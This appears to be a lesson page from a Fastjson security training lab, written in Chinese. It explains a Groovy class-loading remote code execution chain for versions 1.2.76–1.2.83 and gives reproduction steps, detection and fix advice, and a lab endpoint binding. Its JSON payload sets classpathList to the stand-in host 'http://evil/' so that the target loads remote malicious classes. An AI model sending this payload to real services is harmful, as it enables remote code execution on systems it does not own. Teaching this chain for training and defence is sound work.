---
id: groovy-rce
title: Groovy 类加载 RCE
category: RCE链
navLabel: Groovy RCE
navOrder: 23
learnOrder: 40
difficulty: 高级
affected: "1.2.76~1.2.83"
dependencies: groovy
scenario: groovy-rce
businessEndpoint: /app/api/profile/save
businessField: prefs
summary: 缓存 CompilationFailedException，配置 classpathList 指向远程 HTTP，加载恶意 Groovy ASTTransformation 执行命令。
versions: 1.2.76~1.2.83
---

# Groovy 类加载 RCE

## 概览
缓存 CompilationFailedException，配置 classpathList 指向远程 HTTP，加载恶意 Groovy ASTTransformation 执行命令。

> 适用版本：1.2.76~1.2.83　依赖：groovy

## 原理
- 先缓存异常类绕过限制
- JavaStubCompilationUnit/CompilerConfiguration.classpathList 指向远程类
- 编译阶段加载 ASTTransformation 静态块执行

## 调用链
点击右上「🔗 查看调用链」逐层展开：入口 → 解析/校验 → gadget → sink。

## 触发条件
- 存在 groovy 依赖
- 可控 classpathList
- 可访问恶意 HTTP 类

## 复现步骤
1. 缓存异常类
2. 设置 classpath 远程类
3. 触发编译加载执行

## Payload
```json
{"@type":"org.codehaus.groovy.control.ProcessingUnit","@type":"org.codehaus.groovy.tools.javac.JavaStubCompilationUnit","config":{"@type":"org.codehaus.groovy.control.CompilerConfiguration","classpathList":"http://evil/"}}
```

## 检测与修复
- 升级 Fastjson
- 检测 classpathList 远程地址
- 限制 groovy 编译外部类

## 业务场景绑定
- 业务端点：`/app/api/profile/save`
- 注入字段：`prefs`
- 在右侧「业务场景 → 个人中心/订单查询」中编辑该字段即可复现。
